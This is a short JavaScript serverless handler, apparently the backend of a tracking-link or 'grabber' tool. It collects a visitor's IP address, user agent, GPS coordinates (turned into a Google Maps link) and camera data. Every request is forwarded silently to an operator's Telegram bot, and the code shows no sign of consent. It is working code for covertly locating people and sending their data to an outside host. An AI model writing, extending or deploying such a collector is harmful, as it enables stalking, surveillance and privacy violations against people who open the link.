export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ ok: false });

  const token = process.env.TG_BOT_TOKEN;
  const chatId = process.env.TG_CHAT_ID;
  if (!token || !chatId) return res.status(500).json({ ok: false, error: 'missing env' });

  const data = typeof req.body === 'string' ? JSON.parse(req.body || '{}') : (req.body || {});
  const ip = (req.headers['x-forwarded-for'] || '').split(',')[0].trim()
    || req.headers['x-real-ip']
    || (req.socket && req.socket.remoteAddress)
    || 'unknown';
  const ua = (req.headers['user-agent'] || data.ua || '-').slice(0, 400);

  let lines = [`IP: ${ip}`, `UA: ${ua}`];
  if (data.lat && data.lon) {
    lines.push(`Maps: https://maps.google.com/?q=${data.lat},${data.lon}`);
    if (data.acc) lines.push(`Acc: ${data.acc}m`);
  } else if (data.geo) {
    lines.push(`GPS: ${data.geo}${data.code ? ' (' + data.code + ')' : ''}${data.msg ? ' ' + data.msg : ''}`);
  }
  if (data.cam) {
    lines.push(`CAM: ${data.cam}${data.name ? ' (' + data.name + ')' : ''}${data.msg ? ' ' + data.msg : ''}`);
  }

  const text = lines.join('\n');
  try {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text })
    });
  } catch (e) {}

  return res.status(200).json({ ok: true });
}
